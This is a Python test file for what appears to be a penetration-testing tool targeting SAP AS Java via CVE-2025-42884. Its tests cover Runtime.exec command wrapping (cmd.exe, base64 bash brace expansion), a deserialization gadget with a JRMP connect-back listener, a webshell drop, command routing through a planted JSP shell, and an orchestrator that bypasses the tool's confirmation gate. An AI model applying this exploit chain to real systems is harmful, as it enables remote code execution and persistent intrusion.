#!/usr/bin/env python3
"""Tests for the CVE-2025-42884 OS-exec orchestration in sapmap_exploit.py.

Offline only: sap_cve_2025_42884.rce_42884 is monkeypatched so no JRMP server
is bound and no AS Java node is contacted.  These pin the GUI/autopwn wiring
contract — Runtime.exec-safe command wrapping, the serialVersionUID heuristic,
the vuln/port guards, the Windows-only webshell drop, and that the orchestrator
calls rce_42884 with the gate bypassed (force+confirmed) exactly once.
"""

import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
import modules  # noqa: F401  — registers modules/* subdir paths

import sap_cve_2025_42884 as mod42884
import sapmap_exploit as ex
from sapmap_models import SAPNode


def _java_node(**kw):
    base = dict(sid="SJJ", system_type="AS JAVA", ip="10.0.0.9",
                cve_2025_42884_vulnerable=True, cve_2025_42884_port=50200)
    base.update(kw)
    return SAPNode(**base)


# --- Runtime.exec-safe wrapping -------------------------------------------

def test_wrap_windows_plain_command_gets_cmd_c():
    n = _java_node(os_type="Windows NT")
    assert ex._cve_42884_wrap_for_runtime_exec(n, "whoami") == "cmd.exe /C whoami"


def test_wrap_windows_powershell_passes_through():
    n = _java_node(os_type="Windows NT")
    cmd = "powershell.exe -NoProfile -EncodedCommand AAAA"
    assert ex._cve_42884_wrap_for_runtime_exec(n, cmd) == cmd


def test_wrap_unknown_os_defaults_to_windows():
    n = _java_node(os_type="")
    assert ex._cve_42884_wrap_for_runtime_exec(n, "hostname").startswith("cmd.exe /C ")


def test_wrap_linux_uses_brace_expansion_no_spaces_in_payload_token():
    import base64
    n = _java_node(os_type="Linux")
    wrapped = ex._cve_42884_wrap_for_runtime_exec(n, "id;uname -a")
    # The third StringTokenizer token must be whitespace-free.
    toks = wrapped.split(" ")
    assert toks[0] == "bash" and toks[1] == "-c"
    assert len(toks) == 3, "payload token must not contain spaces"
    b64 = toks[2].split("{echo,")[1].split("}")[0]
    assert base64.b64decode(b64).decode() == "id;uname -a"


# --- serialVersionUID flavour heuristic -----------------------------------

def test_use_75_uid_defaults_true():
    assert ex._cve_42884_use_75_uid(_java_node()) is True


def test_use_74_uid_for_legacy_740_release_hint():
    n = _java_node()
    n.kernel_release = "7.40"
    assert ex._cve_42884_use_75_uid(n) is False


# --- guards ---------------------------------------------------------------

def test_exec_refuses_when_not_vulnerable():
    n = _java_node(cve_2025_42884_vulnerable=False)
    r = ex.execute_cve_2025_42884_command(n, "whoami")
    assert r["success"] is False and "not confirmed" in r["error"]


def test_exec_refuses_when_no_port():
    n = _java_node(cve_2025_42884_port=0)
    # also clear the 31324 fallback port
    n.cve_2025_31324_port = 0
    r = ex.execute_cve_2025_42884_command(n, "whoami")
    assert r["success"] is False and "port" in r["error"].lower()


def test_drop_shell_refuses_on_non_windows():
    n = _java_node(os_type="Linux")
    r = ex.drop_cve_2025_42884_shell(n)
    assert r["success"] is False and "Windows" in r["error"]


# --- orchestrator calls rce_42884 gate-bypassed, maps result --------------

def test_exec_calls_rce_with_gate_bypassed_and_maps_success(monkeypatch):
    captured = {}

    def fake_rce(host, command, listener_host, listener_port=1099, port=50200,
                 use_75_uid=True, timeout=30.0, listen_timeout=30.0,
                 force=False, confirmed=False, **kw):
        captured.update(dict(host=host, command=command,
                             listener_host=listener_host,
                             listener_port=listener_port, port=port,
                             use_75_uid=use_75_uid, force=force,
                             confirmed=confirmed))
        return {"gadget_sent": True, "connect_backs": ["10.0.0.9:51000"],
                "rmi_url": "rmi://1.2.3.4:1099/x", "note": "Gadget DELIVERED"}

    monkeypatch.setattr(mod42884, "rce_42884", fake_rce)
    n = _java_node(os_type="Windows NT")
    r = ex.execute_cve_2025_42884_command(n, "whoami", listener_host="1.2.3.4")

    assert r["success"] is True
    assert r["gadget_sent"] is True
    assert r["output"] == []                      # blind channel
    # The GUI/orchestration path MUST bypass the module's interactive gate.
    assert captured["force"] is True and captured["confirmed"] is True
    assert captured["listener_host"] == "1.2.3.4"
    assert captured["port"] == 50200
    # command is auto-wrapped Runtime.exec-safe (not prewrapped).
    assert captured["command"] == "cmd.exe /C whoami"


def test_exec_blind_failure_surfaces_error(monkeypatch):
    def fake_rce(*a, **k):
        return {"gadget_sent": False, "connect_backs": [],
                "listener_error": "no connect-back", "note": "No connect-back"}

    monkeypatch.setattr(mod42884, "rce_42884", fake_rce)
    n = _java_node(os_type="Windows NT")
    r = ex.execute_cve_2025_42884_command(n, "whoami", listener_host="1.2.3.4")
    assert r["success"] is False
    assert "connect-back" in r["error"]


def test_via_shell_routes_through_existing_webshell_for_output(monkeypatch):
    # A verified webshell already on the shared list → via_shell must use it
    # (captured output) and NOT fall back to the blind gadget.
    calls = {"shell": 0, "rce": 0}

    def fake_run_shell(url, cmd, timeout=6.0):
        calls["shell"] += 1
        if cmd == "echo sapmap_shell_ok":
            return {"success": True, "output": ["sapmap_shell_ok"]}
        return {"success": True, "output": ["nt authority\\system"]}

    import sap_cve_2025_31324 as mod31324
    monkeypatch.setattr(mod31324, "run_dropshell_command", fake_run_shell)
    monkeypatch.setattr(mod42884, "rce_42884",
                        lambda *a, **k: calls.__setitem__("rce", calls["rce"] + 1))

    n = _java_node(os_type="Windows NT")
    n.cve_2025_31324_shells = [{"url": "http://10.0.0.9:50200/irj/x.jsp",
                                "name": "x.jsp", "method": "cve_42884_write"}]
    r = ex.execute_cve_2025_42884_via_shell(n, "whoami")
    assert r["success"] is True
    assert "nt authority\\system" in " ".join(r["output"])
    assert calls["rce"] == 0, "must not fire the blind gadget when a shell works"
